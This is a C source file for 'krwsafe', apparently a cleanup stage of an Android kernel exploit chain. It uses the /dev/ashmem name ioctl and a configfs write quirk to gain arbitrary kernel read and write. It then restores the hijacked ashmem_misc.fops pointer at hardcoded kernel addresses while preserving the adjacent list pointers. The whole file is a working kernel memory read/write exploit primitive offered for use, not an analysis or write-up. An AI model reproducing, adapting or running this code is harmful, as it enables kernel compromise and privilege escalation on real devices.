/*
 * krwsafe - restore ashmem_misc.fops WITHOUT the configfs collateral zero byte
 * corrupting the miscdevice list pointers.
 *
 * krwtool writes 4 bytes with count=5 -> fill_write_buffer()'s
 * "buffer->page[count] = 0" lands on 0xc1012f59 = byte 1 of
 * ashmem_misc.list.next -> misc_list traversal goes through garbage.
 *
 * Here: read list.next/list.prev, write back fops + both pointers (12 bytes,
 * count=13, collateral lands at 0xc1012f61 = inside parent==0, already 0).
 */
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mman.h>

typedef uint32_t u32;
typedef uint8_t u8;

#define ASHMEM_SET_NAME 0x41007701u
#define ASHMEM_MISC_FOPS 0xc1012f54u
#define ASHMEM_FOPS_ADDR 0xc0a8a834u

static int g_fd = -1;
static u8 g_img[0x40];

static void img_set(u32 page)
{
    memset(g_img, 0, sizeof(g_img));
    *(u32 *)(g_img + 0x10) = page;
    *(u32 *)(g_img + 0x18) = 1;
}

static void blob_commit(void)
{
    char name[256];
    int i, j;
    memset(name, 0x41, sizeof(name));
    for (i = 0; i < 0x35; i++)
        name[i] = g_img[0x0b + i] ? (char)g_img[0x0b + i] : 1;
    name[0x35] = 0;
    ioctl(g_fd, ASHMEM_SET_NAME, name);
    for (i = 0x35; i >= 1; i--) {
        if (g_img[0x0b + i - 1] == 0) {
            memset(name, 0x41, sizeof(name));
            for (j = 0; j < i - 1; j++)
                name[j] = g_img[0x0b + j] ? (char)g_img[0x0b + j] : 1;
            name[i - 1] = 0;
            ioctl(g_fd, ASHMEM_SET_NAME, name);
        }
    }
}

static int krw_read(u32 addr, void *buf, u32 len)
{
    u8 *o = (u8 *)buf;
    u32 done = 0;
    while (done < len) {
        u32 chunk = len - done;
        if (chunk > 0xff) chunk = 0xff;
        img_set(addr + done);
        blob_commit();
        errno = 0;
        ssize_t n = pread(g_fd, o + done, chunk, 0);
        if (n <= 0) { fprintf(stderr, "pread fail %08x n=%zd errno=%d\n", addr + done, n, errno); return -1; }
        done += (u32)n;
    }
    return 0;
}

static int krw_write(u32 addr, const void *buf, u32 len)
{
    u8 *p;
    ssize_t r;
    int e;
    if (len == 0 || len >= 0x1000) return -1;
    p = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) return -1;
    if (mprotect(p + 0x1000, 0x1000, PROT_NONE) != 0) { munmap(p, 0x2000); return -1; }
    memcpy(p + 0x1000 - len, buf, len);
    img_set(addr);
    blob_commit();
    errno = 0;
    r = write(g_fd, p + 0x1000 - len, len + 1);
    e = errno;
    munmap(p, 0x2000);
    return (r < 0 && e == EFAULT) ? 0 : -1;
}

int main(void)
{
    u32 img[3] = {0, 0, 0}, back = 0;
    g_fd = open("/dev/ashmem", O_RDWR);
    if (g_fd < 0) { perror("open ashmem"); return 2; }

    u32 cur = 0;
    if (krw_read(ASHMEM_MISC_FOPS, &cur, 4)) return 3;
    printf("fops before = %08x\n", cur);
    if (cur == ASHMEM_FOPS_ADDR) { printf("already restored\n"); return 0; }

    img[0] = ASHMEM_FOPS_ADDR;
    if (krw_read(ASHMEM_MISC_FOPS + 4, &img[1], 8)) { printf("read list ptrs fail\n"); return 4; }
    printf("list.next=%08x list.prev=%08x\n", img[1], img[2]);

    /* length 12 -> count 13 -> collateral zero at 0xc1012f61 (parent byte 1, already 0) */
    if (krw_write(ASHMEM_MISC_FOPS, img, 12)) { printf("write fail\n"); return 5; }

    if (krw_read(ASHMEM_MISC_FOPS, &back, 4)) { printf("readback fail\n"); return 6; }
    printf("fops after = %08x (want %08x)\n", back, ASHMEM_FOPS_ADDR);
    close(g_fd);
    return back == ASHMEM_FOPS_ADDR ? 0 : 7;
}
